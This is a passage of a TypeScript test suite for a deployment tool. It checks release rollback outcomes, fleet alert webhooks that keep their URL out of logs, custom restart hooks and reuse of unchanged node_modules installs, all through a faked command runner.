    const rt = makeReleaseRuntime({ fail: ['run-smoke'] });
    const prevDir = `/srv/app/${rt.cfg.currentLink}`;
    const flipBack = `ln -s ${rt.cfg.currentLink} /srv/app/.dk-swap.$$.current`;
    let flippedBack = false;
    let dropsLeft = dropRestarts;
    let procCwd = rt.cfg.canonical;
    const alertSends: Array<{ file: string; args: string[]; options: any }> = [];
    const inner = rt.runtime.execFileSync;
    const execFileSync = (file: string, args: string[], options: any) => {
      if (file === process.execPath) {
        alertSends.push({ file, args, options });
        if (alertSendFails) throw new Error('send failed');
        return '';
      }
      const cmd = args[args.length - 1];
      if (cmd.includes(flipBack)) flippedBack = true;
      if (flippedBack && curlFailsAfterFlip && cmd.includes('curl')) { rt.calls.push(cmd); const err: any = new Error('fake failure: curl'); err.stdout = ''; throw err; }
      if (flippedBack && !smokeFailsOnPrevious && cmd.includes('run-smoke')) { rt.calls.push(cmd); return ''; }
      if (flippedBack && /pm2 startOrRestart/.test(cmd)) {
        if (dropsLeft > 0) { dropsLeft -= 1; rt.calls.push(cmd); return ''; }
        procCwd = prevDir;
      }
      if (cmd.includes('readlink -f /proc/')) { rt.calls.push(cmd); return procCwd; }
      if (cmd.includes(`readlink -f ${prevDir}`)) { rt.calls.push(cmd); return prevDir; }
      return inner(file, args, options);
    };
    return { ...rt, alertSends, runtime: { execFileSync } };
  }

  const run = (rt: ReturnType<typeof rollbackRuntime>, { env = {}, options = {} }: { env?: Record<string, string>; options?: any } = {}) => {
    const config = relConfig({ postDeployChecks: [smoke], deliveryEvent: { command: 'emit-event' } });
    const warnings: string[] = [];
    const log = { ...kit.makeLogger(() => {}, () => {}), warning: (m: string) => warnings.push(m) };
    let thrown: Error | undefined;
    try { release.deployRelease(config, options, { ...ctx(rt.runtime), log, env }); } catch (e) { thrown = e as Error; }
    return { thrown, warnings };
  };

  it('P1: candidate processes that stay online do not count as the rollback target running', () => {
    const rt = rollbackRuntime({ dropRestarts: 99, curlFailsAfterFlip: true });
    run(rt, { options: { skipMigrate: true } });
    const last = journalsOf(rt.calls).at(-1);
    expect(last).toMatchObject({ phase: 'post-deploy-rollback-failed', recoveryOutcome: 'rollback-failed-not-started' });
    expect(eventsOf(rt.inputs).at(-1)).toMatchObject({ appsState: 'not-running', activeRelease: rt.cfg.currentLink });
  });

  it('P1: counts as running once every app is online from the rollback target', () => {
    const rt = rollbackRuntime({ dropRestarts: 1, curlFailsAfterFlip: true });
    run(rt, { options: { skipMigrate: true } });
    expect(journalsOf(rt.calls).at(-1)).toMatchObject({ recoveryOutcome: 'rollback-failed-running' });
    expect(eventsOf(rt.inputs).at(-1)).toMatchObject({ appsState: 'running' });
  });

  it('P2: a rollback that verifies cleanly still records the identical-failure note and stays rolled-back', () => {
    const rt = rollbackRuntime();
    const { thrown } = run(rt);
    expect(thrown?.message).toMatch(/public-smoke/);
    const last = journalsOf(rt.calls).at(-1);
    expect(last).toMatchObject({ phase: 'post-deploy-rolled-back', recoveryOutcome: 'rolled-back', recoveryNote: IDENTICAL });
    expect(eventsOf(rt.inputs).at(-1)).toMatchObject({
      note: IDENTICAL, recovery: { outcome: 'rolled-back', verified: true },
    });
    expect(rt.alertSends).toHaveLength(0);
  });

  it('P2: no note when the check passes on the rollback target', () => {
    const rt = rollbackRuntime({ smokeFailsOnPrevious: false });
    run(rt);
    expect(journalsOf(rt.calls).at(-1).recoveryNote).toBeUndefined();
    expect(eventsOf(rt.inputs).at(-1).note).toBeUndefined();
  });

  it('P3: a restored target whose restart stays offline is its own outcome and names the rollback target', () => {
    // verify must fail for the recovery to throw: health fails after the flip-back
    const failing = rollbackRuntime({ dropRestarts: 99, curlFailsAfterFlip: true });
    run(failing);
    const last = journalsOf(failing.calls).at(-1);
    expect(last).toMatchObject({ recoveryOutcome: 'rollback-failed-not-started', recoveryNote: IDENTICAL });
    const event = eventsOf(failing.inputs).at(-1);
    expect(event).toMatchObject({
      appsState: 'not-running', activeRelease: failing.cfg.currentLink,
      recovery: { outcome: 'rollback-failed-not-started', verified: false },
    });
    expect(event.activeRevision).toBeUndefined();
  });

  describe('P4: fleet alert webhook', () => {
    const cases: Array<[string, () => ReturnType<typeof rollbackRuntime>, any]> = [
      ['rollback-failed-running', () => rollbackRuntime({ curlFailsAfterFlip: true }), {}],
      ['rollback-failed-not-started', () => rollbackRuntime({ dropRestarts: 99, curlFailsAfterFlip: true }), {}],
    ];
    it.each(cases)('posts once for %s, URL only in the env', (outcome, make, options) => {
      const rt = make();
      run(rt, { env: { DISCORD_ALERT_WEBHOOK: WEBHOOK }, options });
      expect(journalsOf(rt.calls).at(-1).recoveryOutcome).toBe(outcome);
      expect(rt.alertSends).toHaveLength(1);
      const [send] = rt.alertSends;
      expect(send.args).toContain('alert-discord');
      expect(JSON.stringify(send.args)).not.toContain('SECRET-TOKEN');
      expect(send.options.env.DISCORD_ALERT_WEBHOOK).toBe(WEBHOOK);
      expect(JSON.parse(send.options.input).alerts[0]).toMatchObject({ status: 'crit', message: expect.stringContaining(outcome) });
      expect(send.options.input).not.toContain('SECRET-TOKEN');
    });

    it('posts for rollback-failed (restore failed) too', () => {
      const base = makeReleaseRuntime({ fail: ['run-smoke', 'run-restore'] });
      const sends: any[] = [];
      const runtime = { execFileSync: (f: string, a: string[], o: any) => (f === process.execPath ? (sends.push({ a, o }), '') : base.runtime.execFileSync(f, a, o)) };
      const config = relConfig({ postDeployChecks: [smoke] });
      expect(() => release.deployRelease(config, {}, { ...ctx(runtime), env: { DISCORD_ALERT_WEBHOOK: WEBHOOK } })).toThrow(/MANUAL RECOVERY/);
      expect(sends).toHaveLength(1);
      expect(JSON.parse(sends[0].o.input).alerts[0].message).toContain('rollback-failed');
    });

    it('is skipped when the webhook env is unset', () => {
      const rt = rollbackRuntime({ curlFailsAfterFlip: true });
      run(rt, { env: {} });
      expect(rt.alertSends).toHaveLength(0);
    });

    it('a send failure only warns: same outcome, same thrown error, no URL in the log', () => {
      const ok = rollbackRuntime({ curlFailsAfterFlip: true });
      const okRun = run(ok, { env: { DISCORD_ALERT_WEBHOOK: WEBHOOK } });
      const bad = rollbackRuntime({ curlFailsAfterFlip: true, alertSendFails: true });
      const badRun = run(bad, { env: { DISCORD_ALERT_WEBHOOK: WEBHOOK } });
      expect(badRun.thrown?.message).toBe(okRun.thrown?.message);
      expect(journalsOf(bad.calls).at(-1).recoveryOutcome).toBe('rollback-failed-running');
      expect(badRun.warnings.some((m) => /fleet alert webhook/.test(m))).toBe(true);
      expect(badRun.warnings.join('\n')).not.toContain('SECRET-TOKEN');
    });
  });
});

describe('PKG-272 release custom activation', () => {
  const hook = 'guarded-activate-runtime';
  const customConfig = () => {
    const config = relConfig();
    config.hooks.restart = hook;
    return config;
  };

  it('RESTART_DEFAULT preserves the stable ecosystem command', () => {
    expect(release.pm2Activate(relConfig(), { root: '/srv/app' }))
      .toBe('pm2 startOrRestart /srv/app/shared/ecosystem.config.cjs --update-env');
  });

  it.each(['migrate', 'skip', 'none'])('RESTART_FORWARD uses the override after flip: %s', mode => {
    const rt = makeReleaseRuntime({ restartHook: hook, pending: '0' });
    const config = customConfig();
    if (mode === 'none') config.hooks.pendingMigrations = 'check-pending';
    release.deployRelease(config, { skipMigrate: mode === 'skip' }, ctx(rt.runtime));
    const start = rt.calls.findIndex(command => command.includes(hook));
    const flip = rt.calls.findIndex(command => /mv -Tf .*\/current/.test(command));
    expect(start).toBeGreaterThan(flip);
    expect(flip).toBeGreaterThan(-1);
    expect(rt.calls.some(command => command.includes('pm2 startOrRestart'))).toBe(false);
  });

  it('RESTART_FORWARD_REJECT cannot treat a healthy process as an accepted activation', () => {
    const rt = makeReleaseRuntime({ restartHook: hook, rejectedHookLeavesOnline: true, fail: [hook],
      canonical: '/srv/app/releases/00000000aaaa-20260709T090000Z' });
    let failure: Error | undefined;
    try { release.deployRelease(customConfig(), { skipMigrate: true }, ctx(rt.runtime)); }
    catch (error) { failure = error as Error; }
    expect(failure?.message).toMatch(/MANUAL RECOVERY REQUIRED/);
    const journals = rt.calls.filter(command => command.includes('.deploy-kit-state.json.tmp'))
      .map(command => JSON.parse(/printf '%s' '(.*?)' > /.exec(command)![1]));
    expect(journals.at(-1).phase).not.toBe('recovered');
    expect(rt.calls.some(command => command.includes(hook))).toBe(true);
    expect(rt.calls.some(command => command.includes('pm2 startOrRestart'))).toBe(false);
  });

  it('RESTART_PREMIGRATION_REJECT preserves hook rejection during previous-release resumption', () => {
    const rt = makeReleaseRuntime({ restartHook: hook, rejectedHookLeavesOnline: true, fail: ['run-backup', hook],
      canonical: '/srv/app/releases/00000000aaaa-20260709T090000Z' });
    expect(() => release.deployRelease(customConfig(), {}, ctx(rt.runtime)))
      .toThrow(/MANUAL RECOVERY|required|failed to bring/i);
    expect(rt.calls.some(command => command.includes(hook))).toBe(true);
    expect(rt.calls.some(command => command.includes('pm2 startOrRestart'))).toBe(false);
  });

  it('RESTART_MANUAL uses the override for the selected previous target', () => {
    const rt = makeReleaseRuntime({ restartHook: hook,
      canonical: '/srv/app/releases/00000000bbbb-20260708T090000Z' });
    release.rollbackRelease(customConfig(), {}, ctx(rt.runtime));
    expect(rt.calls.filter(command => command.includes(hook))).toHaveLength(1);
    expect(rt.calls.some(command => command.includes('pm2 startOrRestart'))).toBe(false);
  });

  it('RESTART_MANUAL_REJECT rejects both rollback and recovery hooks despite an online process', () => {
    const rt = makeReleaseRuntime({ restartHook: hook, fail: [hook],
      canonical: '/srv/app/releases/00000000aaaa-20260709T090000Z' });
    expect(() => release.rollbackRelease(customConfig(), {}, ctx(rt.runtime)))
      .toThrow(/MANUAL RECOVERY REQUIRED.*custom restart hook/i);
    expect(rt.calls.filter(command => command.includes(hook))).toHaveLength(2);
    expect(rt.calls.some(command => command.includes('pm2 startOrRestart'))).toBe(false);
  });
});

describe('PKG-272 custom activation recovery paths', () => {
  const hook = 'guarded-activate-runtime';
  const configWithHook = () => {
    const config = relConfig();
    config.hooks.restart = hook;
    return config;
  };

  it('RESTART_DRY_RUN plans custom activation without a target execution seam', () => {
    const config = configWithHook();
    const plan = cli.dryRunContext(config);
    expect(plan.runtime.realExecFileSync).toBe(plan.runtime.execFileSync);
    const planned = plan.runtime.execFileSync;
    const calls: string[] = [];
    const observe = (file: string, args: string[]) => {
      calls.push([file, ...args].join(' '));
      return planned(file, args);
    };
    plan.runtime.execFileSync = observe;
    plan.runtime.realExecFileSync = observe;
    const result = release.deployRelease(config, {}, plan);
    expect(result.healthy).toBe(true);
    expect(calls.filter(command => command.includes(hook))).toHaveLength(1);
    expect(calls.some(command => command.includes('pm2 startOrRestart'))).toBe(false);
  });

  it('RESTART_POINTER_FAILURE never invokes a custom hook after an unconfirmed recovery flip', () => {
    const rt = makeReleaseRuntime();
    rt.cfg.fail.push('check-port', 'ln -s ' + rt.cfg.currentLink + ' ');
    const config = configWithHook();
    config.preRestartChecks = [{ name: 'port', command: 'check-port' }];
    expect(() => release.rollbackRelease(config, {}, ctx(rt.runtime))).toThrow(/MANUAL RECOVERY REQUIRED/);
    expect(rt.calls.some(command => command.includes('ln -s ' + rt.cfg.previousLink))).toBe(true);
    expect(rt.calls.some(command => command.includes('ln -s ' + rt.cfg.currentLink))).toBe(true);
    expect(rt.calls.some(command => command.includes(hook))).toBe(false);
    expect(rt.calls.some(command => command.includes('pm2 startOrRestart'))).toBe(false);
  });

  it('RESTART_ONLINE_FALLBACK rechecks a rejected custom hook even with matching online processes', () => {
    const rt = makeReleaseRuntime({ restartHook: hook, fail: ['run-smoke'] });
    const config = configWithHook();
    config.postDeployChecks = [{ name: 'smoke', command: 'run-smoke', onFailure: 'rollback' }];
    let attempts = 0;
    const inner = rt.runtime.execFileSync;
    const runtime = {
      execFileSync(file: string, args: string[], options: { input?: string } = {}) {
        const command = args.at(-1) || '';
        if (command.includes('ln -s ' + rt.cfg.currentLink + ' ')) {
          rt.cfg.canonical = '/srv/app/' + rt.cfg.currentLink;
        }
        if (command.includes(hook)) {
          attempts++;
          if (attempts > 1) {
            rt.calls.push(command);
            throw Object.assign(new Error('activation rejected'), { stdout: '', status: 1 });
          }
        }
        return inner(file, args, options);
      },
    };
    expect(() => release.deployRelease(config, { skipMigrate: true }, ctx(runtime)))
      .toThrow(/MANUAL RECOVERY REQUIRED/);
    expect(attempts).toBe(3); // forward, resume, then guarded fallback despite online matching cwd
    expect(rt.calls.some(command => command.includes('pm2 startOrRestart'))).toBe(false);
  });
});

describe('PKG-272 probe-first zero migrations', () => {
  it('RESTART_PROBE_FIRST_NO_MIGRATION activates without stop, backup or migration after a zero proof', () => {
    const hook = 'guarded-activate-runtime';
    const rt = makeReleaseRuntime({ restartHook: hook, pending: '0' });
    const config = relConfig();
    Object.assign(config.hooks, { restart: hook, pendingMigrations: 'check-pending', migrationsExclusive: true });
    expect(release.deployRelease(config, {}, ctx(rt.runtime)).healthy).toBe(true);
    expect(rt.calls.some(command => command.includes('check-pending'))).toBe(true);
    expect(rt.calls.some(command => /pm2 stop |run-backup|run-migrate/.test(command))).toBe(false);
    expect(rt.calls.filter(command => command.includes(hook))).toHaveLength(1);
    expect(rt.calls.some(command => command.includes('pm2 startOrRestart'))).toBe(false);
  });
});

describe('release deploy — unchanged install reuse (PKG-315)', () => {
  const FP = 'c'.repeat(64);
  const OTHER = 'd'.repeat(64);
  const CURRENT = '/srv/app/releases/00000000aaaa-20260709T090000Z';
  const CANDIDATE = '/srv/app/releases/a1b2c3d4e5f6-20260710T090000Z';

  // Wraps the release fake with per-directory node_modules markers: the fingerprint script prints `fingerprints[dir]`.
  function withMarkers(markers: Record<string, string>, fingerprints: Record<string, string>, over: any = {}) {
    const rt = makeReleaseRuntime(over);
    const seen: string[] = [];
    const execFileSync = (f: string, args: string[], o: any) => {
      const full = args[args.length - 1];
      const dir = /^cd '?([^' ]+)'? && /.exec(full)?.[1] || '';
      const cmd = full.replace(/^cd '?[^' ]+'? && /, '');
      if (cmd.includes('process.version')) return `${fingerprints[dir] ?? ''}\n`;
      if (cmd.startsWith('[ -d node_modules ]')) return `${markers[dir] ?? ''}\n`;
      if (cmd.startsWith('cp -a --reflink=auto')) { seen.push(full); markers[dir] = markers[/'([^']+)\/node_modules'/.exec(cmd)![1]]; return ''; }
      if (cmd.startsWith("printf '%s\\n' '")) { markers[dir] = /'([0-9a-f]{64})'/.exec(cmd)![1]; return ''; }
      return (rt.runtime.execFileSync as any)(f, args, o);
    };
    return { ...rt, runtime: { execFileSync }, copies: seen };
  }
  const installs = (calls: string[]) => calls.filter((c) => / npm ci$/.test(c));

  it('copies the current release node_modules and skips hooks.install when the fingerprint is unchanged', () => {
    const markers: Record<string, string> = { [CURRENT]: FP };
    const marks: Array<{ step: string }> = [];
    const notes: string[] = [];
    const rt = withMarkers(markers, { [CANDIDATE]: FP });
    const result = release.deployRelease(relConfig(), {}, { ...ctx(rt.runtime), onStep: (e: any) => marks.push(e), timing: { annotate: (n: string) => notes.push(n) } });
    expect(installs(rt.calls)).toHaveLength(0);
    expect(rt.copies).toHaveLength(1);
    expect(rt.copies[0]).toContain(`cp -a --reflink=auto '${CURRENT}/node_modules' node_modules`);
    expect(rt.copies[0]).not.toMatch(/ -[a-z]*l/);
    expect(result.steps).toContain('install:unchanged');
    expect(notes).toEqual(['unchanged']);
    expect(marks.map((m) => m.step)).toContain('verify-pins');
    expect(markers[CANDIDATE]).toBe(FP);
  });

  it('installs and records the fingerprint when the current release was built from a different one', () => {
    const markers: Record<string, string> = { [CURRENT]: OTHER };
    const rt = withMarkers(markers, { [CANDIDATE]: FP });
    release.deployRelease(relConfig(), {}, ctx(rt.runtime));
    expect(installs(rt.calls)).toHaveLength(1);
    expect(rt.copies).toHaveLength(0);
    expect(markers[CANDIDATE]).toBe(FP);
  });

  it('installs when the current release has no node_modules marker', () => {
    const markers: Record<string, string> = {};
    const rt = withMarkers(markers, { [CANDIDATE]: FP });
    release.deployRelease(relConfig(), {}, ctx(rt.runtime));
    expect(installs(rt.calls)).toHaveLength(1);
  });

  it('a failed install records no fingerprint on the candidate', () => {
    const markers: Record<string, string> = { [CURRENT]: OTHER };
    const rt = withMarkers(markers, { [CANDIDATE]: FP }, { fail: [' npm ci'] });
    expect(() => release.deployRelease(relConfig(), {}, ctx(rt.runtime))).toThrow();
    expect(markers[CANDIDATE]).toBeUndefined();
  });

  it.each([
    ['list read', 'rm -rf node_modules'],
    ['workspace copy', "rm -rf './packages/api/node_modules' './packages/web/node_modules' node_modules"],
  ])('a failed %s removes what was copied into the candidate and installs', (broken, removal) => {
    const tracked = ['api', 'kept', 'web'].map((n) => `packages/${n}/package.json\0`).join('');
    const rt = withMarkers({ [CURRENT]: FP }, { [CANDIDATE]: FP }, { tracked });
    const inner = rt.runtime.execFileSync;
    const execFileSync = (f: string, args: string[], o: any) => {
      const full = args[args.length - 1];
      const fail = () => { rt.calls.push(full); throw Object.assign(new Error('fake failure'), { status: 1, stdout: 'made\n' }); };
      if (full.includes('git ls-files -z') && broken === 'list read') fail();
      if (full.includes('then echo made')) {
        if (full.includes('packages/web/')) fail();
        return full.includes('packages/api/') ? 'made\n' : '';
      }
      if (full.includes('rm -rf') || / npm ci$/.test(full)) rt.calls.push(full);
      return inner(f, args, o);
    };
    const result = release.deployRelease(relConfig(), {}, ctx({ execFileSync }));
    const removals = rt.calls.filter((c) => c.includes('rm -rf') && c.includes('node_modules'));
    expect([...new Set(removals)]).toEqual([`cd ${CANDIDATE} && ${removal}`]);
    expect(rt.calls.findIndex((c) => / npm ci$/.test(c))).toBeGreaterThan(rt.calls.indexOf(removals[0]));
    expect(result.steps).toContain('install');
  });

  it('skipUnchangedInstall: false and --force-install both install', () => {
    for (const [config, options] of [[relConfig({ skipUnchangedInstall: false }), {}], [relConfig(), { forceInstall: true }]] as const) {
      const rt = withMarkers({ [CURRENT]: FP }, { [CANDIDATE]: FP });
      release.deployRelease(config, options, ctx(rt.runtime));
      expect(installs(rt.calls)).toHaveLength(1);
    }
  });
});
